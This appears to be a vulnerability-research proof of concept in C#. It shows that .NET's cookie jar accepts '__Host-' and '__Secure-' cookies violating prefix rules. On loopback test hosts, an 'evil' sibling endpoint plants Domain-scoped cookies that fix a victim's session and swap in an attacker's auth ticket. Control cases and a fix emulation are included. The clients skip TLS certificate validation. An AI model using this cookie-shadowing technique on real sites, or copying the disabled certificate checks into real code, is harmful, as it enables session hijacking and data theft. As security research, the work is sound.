// Inert loopback probe for reserved cookie-name prefix acceptance.
// Synthetic names only (a.example.com / b.example.com); no real targets.

using System.Collections.Concurrent;
using System.Diagnostics;
using System.Net;
using System.Net.Http;
using System.Net.Security;
using System.Runtime.InteropServices;
using System.Security.Claims;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;

using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authentication.Cookies;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.Server.Kestrel.Core;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Logging;

namespace V5E023;

internal static class Program
{
    private const string HostA = "a.example.com";
    private const string HostB = "b.example.com";
    private const int Port = 5443;
    private static readonly string BaseA = $"https://{HostA}:{Port}";
    private static readonly string BaseB = $"https://{HostB}:{Port}";

    private static int s_checks;
    private static int s_failures;

    public static async Task<int> Main(string[] args)
    {
        if (args.Length > 0 && args[0] == "server")
        {
            return await RunServerAsync();
        }

        await RunClientAsync();
        Console.WriteLine($"FINAL checks={s_checks} failures={s_failures}");
        return s_failures == 0 ? 0 : 1;
    }

    private static void Check(string name, bool ok, string detail)
    {
        s_checks++;
        if (!ok)
        {
            s_failures++;
        }
        Console.WriteLine($"CHECK {(ok ? "PASS" : "FAIL")} {name} :: {detail}");
    }

    private static X509Certificate2 CreateServerCertificate()
    {
        using RSA rsa = RSA.Create(2048);
        var req = new CertificateRequest("CN=example.com", rsa, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        var san = new SubjectAlternativeNameBuilder();
        san.AddDnsName(HostA);
        san.AddDnsName(HostB);
        san.AddDnsName("example.com");
        req.CertificateExtensions.Add(san.Build());
        using X509Certificate2 cert = req.CreateSelfSigned(DateTimeOffset.UtcNow.AddDays(-1), DateTimeOffset.UtcNow.AddDays(7));
        byte[] pfx = cert.Export(X509ContentType.Pfx, "v5e023");
        return X509CertificateLoader.LoadPkcs12(pfx, "v5e023", X509KeyStorageFlags.Exportable);
    }

    private static async Task<int> RunServerAsync()
    {
        var builder = WebApplication.CreateBuilder();
        builder.Logging.ClearProviders();
        builder.WebHost.ConfigureKestrel(k =>
        {
            X509Certificate2 cert = CreateServerCertificate();
            k.Listen(IPAddress.Loopback, Port, o => o.UseHttps(cert));
        });
        builder.Services.AddDistributedMemoryCache();
        builder.Services.AddSession(o =>
        {
            o.Cookie.Name = "__Host-session";
            o.Cookie.Path = "/";
            o.Cookie.SecurePolicy = CookieSecurePolicy.Always;
            o.Cookie.HttpOnly = true;
            o.Cookie.SameSite = SameSiteMode.Lax;
        });
        builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
            .AddCookie(o =>
            {
                o.Cookie.Name = "__Host-auth";
                o.Cookie.Path = "/";
                o.Cookie.SecurePolicy = CookieSecurePolicy.Always;
                o.Cookie.HttpOnly = true;
                o.Cookie.SameSite = SameSiteMode.Lax;
                o.Events.OnRedirectToLogin = ctx =>
                {
                    ctx.Response.StatusCode = StatusCodes.Status401Unauthorized;
                    return Task.CompletedTask;
                };
                o.Events.OnRedirectToAccessDenied = ctx =>
                {
                    ctx.Response.StatusCode = StatusCodes.Status403Forbidden;
                    return Task.CompletedTask;
                };
            });
        builder.Services.AddAuthorization();

        WebApplication app = builder.Build();
        var authStore = new ConcurrentDictionary<string, ConcurrentQueue<string>>(StringComparer.Ordinal);

        app.Use(async (ctx, next) =>
        {
            Console.WriteLine($"REQ {ctx.Request.Method} host={ctx.Request.Host} path={ctx.Request.Path}{ctx.Request.QueryString} cookie=[{ctx.Request.Headers.Cookie}]");
            await next();
            foreach (string? sc in ctx.Response.Headers["Set-Cookie"])
            {
                Console.WriteLine($"RESP host={ctx.Request.Host} set-cookie=[{sc}]");
            }
        });
        app.UseSession();
        app.UseAuthentication();
        app.UseAuthorization();

        app.MapGet("/ping", () => Results.Text("pong"));
        app.MapGet("/noop", () => Results.Text("noop"));
        app.MapGet("/session-init", async (HttpContext ctx, string? value) =>
        {
            ctx.Session.SetString("v", value ?? "none");
            await ctx.Session.CommitAsync();
            return Results.Text($"session-init={value}");
        });
        app.MapGet("/session-set", async (HttpContext ctx, string? value) =>
        {
            ctx.Session.SetString("v", value ?? "none");
            await ctx.Session.CommitAsync();
            return Results.Text($"session-set={value}");
        });
        app.MapGet("/session-get", (HttpContext ctx) =>
            Results.Text($"session-get={ctx.Session.GetString("v") ?? "(none)"}"));
        app.MapGet("/whoami-session", (HttpContext ctx) =>
        {
            string header = ctx.Request.Headers.Cookie.ToString();
            string parsed = ctx.Request.Cookies["__Host-session"] ?? "(none)";
            string session = ctx.Session.GetString("v") ?? "(none)";
            Console.WriteLine($"SERVER-SESSION host={ctx.Request.Host} header=[{header}] parsed=[{parsed}] session=[{session}]");
            return Results.Text($"parsed={parsed}; session={session}");
        });
        app.MapGet("/evil-set-session", (HttpContext ctx, string? value) =>
        {
            ctx.Response.Headers.Append("Set-Cookie", $"__Host-session={value}; Domain=example.com; Path=/; Secure; HttpOnly");
            return Results.Text("evil-set-session");
        });
        app.MapGet("/login", async (HttpContext ctx, string? user) =>
        {
            var identity = new ClaimsIdentity(
                new[] { new Claim(ClaimTypes.Name, user ?? "anonymous") },
                CookieAuthenticationDefaults.AuthenticationScheme);
            await ctx.SignInAsync(CookieAuthenticationDefaults.AuthenticationScheme, new ClaimsPrincipal(identity));
            return Results.Text($"login={user}");
        });
        app.MapGet("/auth-whoami", (HttpContext ctx) =>
        {
            string header = ctx.Request.Headers.Cookie.ToString();
            string name = ctx.User.Identity?.Name ?? "anonymous";
            Console.WriteLine($"SERVER-AUTH host={ctx.Request.Host} header=[{header}] name=[{name}]");
            return Results.Text($"auth-whoami={name}");
        });
        app.MapGet("/auth-submit", (HttpContext ctx, string? value) =>
        {
            string? user = ctx.User.Identity?.Name;
            if (ctx.User.Identity?.IsAuthenticated != true || user is null)
            {
                return Results.Unauthorized();
            }
            authStore.GetOrAdd(user, _ => new ConcurrentQueue<string>()).Enqueue(value ?? string.Empty);
            Console.WriteLine($"SERVER-AUTH submit user=[{user}] value=[{value}]");
            return Results.Text("auth-submit-ok");
        });
        app.MapGet("/auth-dump", (HttpContext ctx) =>
        {
            string? user = ctx.User.Identity?.Name;
            if (ctx.User.Identity?.IsAuthenticated != true || user is null)
            {
                return Results.Unauthorized();
            }
            string values = authStore.TryGetValue(user, out ConcurrentQueue<string>? q) ? string.Join("|", q) : "(none)";
            Console.WriteLine($"SERVER-AUTH dump user=[{user}] values=[{values}]");
            return Results.Text($"auth-dump user={user} values={values}");
        });
        app.MapGet("/evil-set-auth", (HttpContext ctx, string? value) =>
        {
            ctx.Response.Headers.Append("Set-Cookie", $"__Host-auth={value}; Domain=example.com; Path=/; Secure; HttpOnly");
            return Results.Text("evil-set-auth");
        });

        await app.RunAsync();
        return 0;
    }

    private static HttpClient MakeClient(CookieContainer jar)
    {
        var handler = new HttpClientHandler
        {
            CookieContainer = jar,
            UseCookies = true,
            AllowAutoRedirect = false,
            UseProxy = false,
            ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator,
        };
        return new HttpClient(handler);
    }

    private static string CookieValue(CookieContainer jar, string uri, string name)
    {
        foreach (Cookie c in jar.GetCookies(new Uri(uri)))
        {
            if (string.Equals(c.Name, name, StringComparison.Ordinal))
            {
                return c.Value;
            }
        }
        return string.Empty;
    }

    private static string DumpJar(CookieContainer jar, Uri uri)
    {
        var sb = new StringBuilder();
        foreach (Cookie c in jar.GetCookies(uri))
        {
            sb.Append($"{c.Name}={c.Value}@domain:{c.Domain};path:{c.Path};secure:{c.Secure}; ");
        }
        return sb.ToString();
    }

    private static (string Name, bool Secure, bool HasDomain, bool HasPath, string Path) ParseSetCookie(string header)
    {
        string[] parts = header.Split(';');
        string pair = parts[0].Trim();
        int eq = pair.IndexOf('=');
        string name = eq >= 0 ? pair[..eq].Trim() : pair;
        bool secure = false;
        bool hasDomain = false;
        bool hasPath = false;
        string path = string.Empty;
        for (int i = 1; i < parts.Length; i++)
        {
            string p = parts[i].Trim();
            if (p.Equals("Secure", StringComparison.OrdinalIgnoreCase))
            {
                secure = true;
            }
            else if (p.StartsWith("Domain=", StringComparison.OrdinalIgnoreCase))
            {
                hasDomain = true;
            }
            else if (p.StartsWith("Path=", StringComparison.OrdinalIgnoreCase))
            {
                hasPath = true;
                path = p[5..];
            }
        }
        return (name, secure, hasDomain, hasPath, path);
    }

    private static bool PrefixRuleAccepts(string header)
    {
        var c = ParseSetCookie(header);
        if (c.Name.StartsWith("__Host-", StringComparison.OrdinalIgnoreCase))
        {
            return c.Secure && !c.HasDomain && c.HasPath && c.Path == "/";
        }
        if (c.Name.StartsWith("__Secure-", StringComparison.OrdinalIgnoreCase))
        {
            return c.Secure;
        }
        return true;
    }

    private static async Task RunClientAsync()
    {
        Console.WriteLine($"SERVED framework={RuntimeInformation.FrameworkDescription}");
        Console.WriteLine($"SERVED os={RuntimeInformation.OSDescription}");
        Console.WriteLine($"SERVED arch={RuntimeInformation.ProcessArchitecture}");
        Console.WriteLine($"SERVED runtime-version={Environment.Version}");
        foreach (Type t in new[] { typeof(CookieContainer), typeof(HttpClient), typeof(HttpContext) })
        {
            string loc = t.Assembly.Location;
            string hash = string.Empty;
            if (!string.IsNullOrEmpty(loc) && File.Exists(loc))
            {
                using var sha = SHA256.Create();
                using FileStream fs = File.OpenRead(loc);
                hash = Convert.ToHexString(sha.ComputeHash(fs)).ToLowerInvariant();
            }
            Console.WriteLine($"SERVED assembly={t.Assembly.GetName().Name} version={t.Assembly.GetName().Version} file={loc} sha256={hash}");
        }

        Uri a = new($"https://{HostA}/");
        Uri b = new($"https://{HostB}/");
        Uri aHttp = new($"http://{HostA}/");
        Uri bHttp = new($"http://{HostB}/");

        // ---- Jar-level RFC 6265bis prefix probes (no sockets) ----
        var j1 = new CookieContainer();
        j1.SetCookies(a, "__Host-sid=ATTACKER; Domain=example.com; Path=/; Secure");
        string h1b = j1.GetCookieHeader(b);
        Check("ARM_HOST_DOMAIN_CROSS_HOST", h1b.Contains("__Host-sid=ATTACKER", StringComparison.Ordinal),
            $"jar={DumpJar(j1, a)} header_to_b=[{h1b}]");

        var j2 = new CookieContainer();
        j2.SetCookies(a, "__Host-sid=GOOD; Path=/; Secure");
        string h2b = j2.GetCookieHeader(b);
        string h2a = j2.GetCookieHeader(a);
        Check("CTRL_HOSTONLY_NOT_CROSS_HOST", h2b.Length == 0 && h2a.Contains("__Host-sid=GOOD", StringComparison.Ordinal),
            $"header_to_b=[{h2b}] header_to_a=[{h2a}]");

        var j3 = new CookieContainer();
        j3.SetCookies(a, "plain=SIBLING; Domain=example.com; Path=/; Secure");
        string h3b = j3.GetCookieHeader(b);
        Check("CTRL_PLAIN_DOMAIN_CROSS_HOST", h3b.Contains("plain=SIBLING", StringComparison.Ordinal), $"header_to_b=[{h3b}]");

        var j4 = new CookieContainer();
        j4.SetCookies(a, "__Host-sid=GOOD; Path=/; Secure");
        j4.SetCookies(b, "__Host-sid=ATTACKER; Domain=example.com; Path=/; Secure");
        string h4a = j4.GetCookieHeader(a);
        int goodIdx = h4a.LastIndexOf("__Host-sid=GOOD", StringComparison.Ordinal);
        int attackIdx = h4a.LastIndexOf("__Host-sid=ATTACKER", StringComparison.Ordinal);
        Check("ARM_SHADOW_HEADER_ORDER", goodIdx >= 0 && attackIdx > goodIdx, $"header_to_a=[{h4a}]");

        var j5 = new CookieContainer();
        j5.SetCookies(a, "__Host-sid=GOOD; Path=/; Secure");
        var j5b = new CookieContainer();
        Check("CTRL_FRESH_JAR_DENY", j5b.GetCookieHeader(b).Length == 0, $"fresh_b=[{j5b.GetCookieHeader(b)}]");

        bool mismatchRejected = false;
        string mismatchDetail = string.Empty;
        try
        {
            var j6 = new CookieContainer();
            j6.SetCookies(a, "__Host-sid=X; Domain=other.com; Path=/; Secure");
            mismatchDetail = $"accepted header={j6.GetCookieHeader(b)}";
        }
        catch (CookieException ex)
        {
            mismatchRejected = true;
            mismatchDetail = ex.Message;
        }
        Check("CTRL_MISMATCHED_DOMAIN_REJECT", mismatchRejected, mismatchDetail);

        var j7 = new CookieContainer();
        j7.SetCookies(a, "__Host-sid=NO_SECURE; Path=/");
        bool j7Accepted = j7.GetCookies(a).Count == 1;
        Check("ARM_HOST_MISSING_SECURE_ACCEPTED", j7Accepted, $"header_to_a=[{j7.GetCookieHeader(a)}]");

        var j8 = new CookieContainer();
        j8.SetCookies(a, "__Host-sid=NO_PATH; Secure");
        bool j8Accepted = j8.GetCookies(a).Count == 1;
        Check("ARM_HOST_MISSING_PATH_ACCEPTED", j8Accepted, $"header_to_a=[{j8.GetCookieHeader(a)}]");

        var j9 = new CookieContainer();
        j9.SetCookies(a, "__Host-sid=BAD_PATH; Domain=example.com; Path=/app; Secure");
        string h9bApp = j9.GetCookieHeader(new Uri($"https://{HostB}/app/x"));
        Check("ARM_HOST_BAD_PATH_ACCEPTED", h9bApp.Contains("__Host-sid=BAD_PATH", StringComparison.Ordinal), $"header_to_bapp=[{h9bApp}]");

        var j10 = new CookieContainer();
        j10.SetCookies(a, "__HOST-sid=UPPER; Domain=example.com; Path=/; Secure");
        string h10b = j10.GetCookieHeader(b);
        Check("ARM_HOST_UPPERCASE_ACCEPTED", h10b.Contains("__HOST-sid=UPPER", StringComparison.Ordinal), $"header_to_b=[{h10b}]");

        var j11 = new CookieContainer();
        j11.SetCookies(a, "__Secure-sid=NO_SECURE; Path=/");
        bool j11Accepted = j11.GetCookies(a).Count == 1;
        Check("ARM_SECURE_MISSING_SECURE_ACCEPTED", j11Accepted, $"header_to_a=[{j11.GetCookieHeader(a)}]");

        var j12 = new CookieContainer();
        j12.SetCookies(a, "__Secure-sid=OK; Domain=example.com; Path=/; Secure");
        string h12b = j12.GetCookieHeader(b);
        Check("CTRL_SECURE_PREFIX_VALID_ACCEPTED", h12b.Contains("__Secure-sid=OK", StringComparison.Ordinal), $"header_to_b=[{h12b}]");

        Check("FIX_RULE_REJECTS_HOST_DOMAIN", !PrefixRuleAccepts("__Host-sid=ATTACKER; Domain=example.com; Path=/; Secure"), "emulated rfc6265bis rule");
        Check("FIX_RULE_REJECTS_HOST_UPPERCASE", !PrefixRuleAccepts("__HOST-sid=UPPER; Domain=example.com; Path=/; Secure"), "emulated rfc6265bis rule");
        Check("FIX_RULE_REJECTS_SECURE_NO_SECURE", !PrefixRuleAccepts("__Secure-sid=NO; Path=/"), "emulated rfc6265bis rule");
        Check("FIX_RULE_ACCEPTS_HOST_VALID", PrefixRuleAccepts("__Host-sid=GOOD; Path=/; Secure"), "emulated rfc6265bis rule");
        Check("FIX_RULE_ACCEPTS_SECURE_DOMAIN", PrefixRuleAccepts("__Secure-sid=OK; Domain=example.com; Path=/; Secure"), "emulated rfc6265bis rule");

        var jFixedDeny = new CookieContainer();
        const string armHeader = "__Host-sid=ATTACKER; Domain=example.com; Path=/; Secure";
        if (PrefixRuleAccepts(armHeader))
        {
            jFixedDeny.SetCookies(a, armHeader);
        }
        Check("FIXED_JAR_DENIES_CROSS_HOST", jFixedDeny.GetCookieHeader(b).Length == 0, $"fresh fixed jar header_to_b=[{jFixedDeny.GetCookieHeader(b)}]");

        var jFixedOk = new CookieContainer();
        const string hostValid = "__Host-sid=GOOD; Path=/; Secure";
        if (PrefixRuleAccepts(hostValid))
        {
            jFixedOk.SetCookies(a, hostValid);
        }
        string fixedA = jFixedOk.GetCookieHeader(a);
        Check("FIXED_JAR_ALLOWS_VALID_HOSTONLY", fixedA.Contains("__Host-sid=GOOD", StringComparison.Ordinal) && jFixedOk.GetCookieHeader(b).Length == 0,
            $"header_to_a=[{fixedA}] header_to_b=[{jFixedOk.GetCookieHeader(b)}]");

        // ---- End-to-end HTTPS stock HttpClientHandler + stock ASP.NET Core Session / CookieAuthentication ----
        // Attacker obtains a legitimate session and a legitimate auth ticket from the victim host.
        var attackerSessionJar = new CookieContainer();
        using (HttpClient attackerSessionClient = MakeClient(attackerSessionJar))
        {
            string init = await attackerSessionClient.GetStringAsync($"{BaseA}/session-init?value=ATTACKER-BASE");
            string attackerSid = CookieValue(attackerSessionJar, BaseA, "__Host-session");
            Check("E2E_ATTACKER_SID_PRESENT", attackerSid.Length > 0, $"init=[{init}] attackerSid=[{attackerSid}]");

            var victimSessionJar = new CookieContainer();
            using (HttpClient victimSessionClient = MakeClient(victimSessionJar))
            {
                string vinit = await victimSessionClient.GetStringAsync($"{BaseA}/session-init?value=VICTIM-START");
                string victimSid = CookieValue(victimSessionJar, BaseA, "__Host-session");
                string before = await victimSessionClient.GetStringAsync($"{BaseA}/session-get");
                Check("E2E_SESSION_VICTIM_START", before.Trim() == "session-get=VICTIM-START" && victimSid != attackerSid,
                    $"vinit=[{vinit}] victimSid=[{victimSid}] before=[{before.Trim()}]");

                string evil = await victimSessionClient.GetStringAsync($"{BaseB}/evil-set-session?value={Uri.EscapeDataString(attackerSid)}");
                Console.WriteLine($"CLIENT victim-session-jar=[{DumpJar(victimSessionJar, new Uri(BaseA))}] evil=[{evil}]");

                string after = await victimSessionClient.GetStringAsync($"{BaseA}/session-get");
                Check("E2E_SESSION_SHADOWED_TO_ATTACKER", after.Trim() == "session-get=ATTACKER-BASE",
                    $"after=[{after.Trim()}]");

                string write = await victimSessionClient.GetStringAsync($"{BaseA}/session-set?value=VICTIM-WRITE-SESSION");
                string readByAttacker;
                using (HttpClient attackerReadClient = MakeClient(attackerSessionJar))
                {
                    readByAttacker = await attackerReadClient.GetStringAsync($"{BaseA}/session-get");
                }
                Check("E2E_SESSION_VICTIM_WRITE_READ_BY_ATTACKER", readByAttacker.Trim() == "session-get=VICTIM-WRITE-SESSION",
                    $"write=[{write}] attacker-read=[{readByAttacker.Trim()}]");

                // Control: without the Domain-bearing prefix cookie, the session is unchanged.
                var ctrlJar = new CookieContainer();
                using HttpClient ctrlClient = MakeClient(ctrlJar);
                await ctrlClient.GetStringAsync($"{BaseA}/session-init?value=CTRL-VICTIM");
                await ctrlClient.GetStringAsync($"{BaseB}/noop");
                string ctrlGet = await ctrlClient.GetStringAsync($"{BaseA}/session-get");
                Check("CTRL_SESSION_UNCHANGED", ctrlGet.Trim() == "session-get=CTRL-VICTIM", $"ctrl=[{ctrlGet.Trim()}]");

                // Default config: HttpClientHandler with its internally created CookieContainer (no explicit jar).
                var attackerDefaultJar = new CookieContainer();
                using (HttpClient attackerDefaultClient = MakeClient(attackerDefaultJar))
                {
                    await attackerDefaultClient.GetStringAsync($"{BaseA}/session-init?value=ATTACKER-DEFAULT");
                    string attackerDefaultSid = CookieValue(attackerDefaultJar, BaseA, "__Host-session");
                    using var defaultHandler = new HttpClientHandler
                    {
                        AllowAutoRedirect = false,
                        UseProxy = false,
                        ServerCertificateCustomValidationCallback = HttpClientHandler.DangerousAcceptAnyServerCertificateValidator,
                    };
                    using var defaultClient = new HttpClient(defaultHandler);
                    await defaultClient.GetStringAsync($"{BaseA}/session-init?value=DEFAULT-HANDLER");
                    await defaultClient.GetStringAsync($"{BaseB}/evil-set-session?value={Uri.EscapeDataString(attackerDefaultSid)}");
                    string dGet = await defaultClient.GetStringAsync($"{BaseA}/session-get");
                    Check("E2E_DEFAULT_HANDLER_JAR_SHADOWED", dGet.Trim() == "session-get=ATTACKER-DEFAULT", $"default-handler=[{dGet.Trim()}]");
                }

                // Repair emulation: a client that enforces the prefix rule before handing Set-Cookie to CookieContainer.
                using var fixedClient = new ManualClient(enforcePrefixRule: true);
                await fixedClient.GetAsync($"{BaseA}/session-init?value=FIXED-VICTIM");
                await fixedClient.GetAsync($"{BaseB}/evil-set-session?value={Uri.EscapeDataString(attackerSid)}");
                string fGet = await fixedClient.GetAsync($"{BaseA}/session-get");
                Check("FIXED_CLIENT_SESSION_NOT_FIXED", fGet.Trim() == "session-get=FIXED-VICTIM",
                    $"fixed-client=[{fGet.Trim()}] skipped={fixedClient.SkippedHeaders}");
            }

            // Auth arm
            var attackerAuthJar = new CookieContainer();
            using (HttpClient attackerAuthClient = MakeClient(attackerAuthJar))
            {
                await attackerAuthClient.GetStringAsync($"{BaseA}/login?user=attacker");
                string attackerAuth = CookieValue(attackerAuthJar, BaseA, "__Host-auth");
                string attackerWho = await attackerAuthClient.GetStringAsync($"{BaseA}/auth-whoami");
                Check("E2E_ATTACKER_AUTH_TICKET_PRESENT", attackerAuth.Length > 0 && attackerWho.Trim() == "auth-whoami=attacker",
                    $"ticket-len={attackerAuth.Length} whoami=[{attackerWho.Trim()}]");

                var victimAuthJar = new CookieContainer();
                using (HttpClient victimAuthClient = MakeClient(victimAuthJar))
                {
                    await victimAuthClient.GetStringAsync($"{BaseA}/login?user=victim");
                    string vWhoBefore = await victimAuthClient.GetStringAsync($"{BaseA}/auth-whoami");
                    Check("CTRL_AUTH_VICTIM_IDENTITY", vWhoBefore.Trim() == "auth-whoami=victim", $"whoami=[{vWhoBefore.Trim()}]");

                    await victimAuthClient.GetStringAsync($"{BaseB}/evil-set-auth?value={Uri.EscapeDataString(attackerAuth)}");
                    Console.WriteLine($"CLIENT victim-auth-jar=[{DumpJar(victimAuthJar, new Uri(BaseA))}]");
                    string vWhoAfter = await victimAuthClient.GetStringAsync($"{BaseA}/auth-whoami");
                    Check("E2E_AUTH_SHADOWED_TO_ATTACKER", vWhoAfter.Trim() == "auth-whoami=attacker", $"whoami=[{vWhoAfter.Trim()}]");

                    string submit = await victimAuthClient.GetStringAsync($"{BaseA}/auth-submit?value=VICTIM-WRITE-AUTH");
                    string attackerDump;
                    using (HttpClient attackerDumpClient = MakeClient(attackerAuthJar))
                    {
                        attackerDump = await attackerDumpClient.GetStringAsync($"{BaseA}/auth-dump");
                    }
                    Check("E2E_AUTH_VICTIM_WRITE_READ_BY_ATTACKER",
                        submit.Trim() == "auth-submit-ok" && attackerDump.Contains("VICTIM-WRITE-AUTH", StringComparison.Ordinal),
                        $"submit=[{submit.Trim()}] attacker-dump=[{attackerDump.Trim()}]");

                    var authCtrlJar = new CookieContainer();
                    using HttpClient authCtrlClient = MakeClient(authCtrlJar);
                    await authCtrlClient.GetStringAsync($"{BaseA}/login?user=control");
                    string ctrlWho = await authCtrlClient.GetStringAsync($"{BaseA}/auth-whoami");
                    await authCtrlClient.GetStringAsync($"{BaseB}/noop");
                    string ctrlWho2 = await authCtrlClient.GetStringAsync($"{BaseA}/auth-whoami");
                    Check("CTRL_AUTH_CONTROL_IDENTITY", ctrlWho.Trim() == "auth-whoami=control" && ctrlWho2.Trim() == "auth-whoami=control",
                        $"whoami-before=[{ctrlWho.Trim()}] whoami-after=[{ctrlWho2.Trim()}]");

                    using var fixedAuth = new ManualClient(enforcePrefixRule: true);
                    await fixedAuth.GetAsync($"{BaseA}/login?user=fixed");
                    await fixedAuth.GetAsync($"{BaseB}/evil-set-auth?value={Uri.EscapeDataString(attackerAuth)}");
                    string fixedWho = await fixedAuth.GetAsync($"{BaseA}/auth-whoami");
                    Check("FIXED_CLIENT_AUTH_NOT_SHADOWED", fixedWho.Trim() == "auth-whoami=fixed",
                        $"fixed-client=[{fixedWho.Trim()}] skipped={fixedAuth.SkippedHeaders}");
                }
            }
        }

        Console.WriteLine("DONE");
    }

    private sealed class ManualClient : IDisposable
    {
        private readonly HttpClient _client;
        private readonly CookieContainer _jar = new();
        private readonly bool _enforcePrefixRule;
        public int SkippedHeaders { get; private set; }

        public ManualClient(bool enforcePrefixRule)
        {
            _enforcePrefixRule = enforcePrefixRule;
            var handler = new SocketsHttpHandler
            {
                UseCookies = false,
                AllowAutoRedirect = false,
                UseProxy = false,
                SslOptions = new SslClientAuthenticationOptions
                {
                    RemoteCertificateValidationCallback = (_, _, _, _) => true,
                },
            };
            _client = new HttpClient(handler);
        }

        public async Task<string> GetAsync(string url)
        {
            var uri = new Uri(url);
            using var req = new HttpRequestMessage(HttpMethod.Get, uri);
            string cookieHeader = _jar.GetCookieHeader(uri);
            if (!string.IsNullOrEmpty(cookieHeader))
            {
                req.Headers.TryAddWithoutValidation("Cookie", cookieHeader);
            }
            using HttpResponseMessage resp = await _client.SendAsync(req);
            string body = await resp.Content.ReadAsStringAsync();
            if (resp.Headers.TryGetValues("Set-Cookie", out IEnumerable<string>? values))
            {
                foreach (string sc in values)
                {
                    if (_enforcePrefixRule && !PrefixRuleAccepts(sc))
                    {
                        SkippedHeaders++;
                        Console.WriteLine($"FIXED-SKIP host={uri.Host} set-cookie=[{sc}]");
                        continue;
                    }
                    _jar.SetCookies(uri, sc);
                }
            }
            if (!resp.IsSuccessStatusCode)
            {
                return $"HTTP {(int)resp.StatusCode} {body}";
            }
            return body;
        }

        public void Dispose() => _client.Dispose();
    }
}
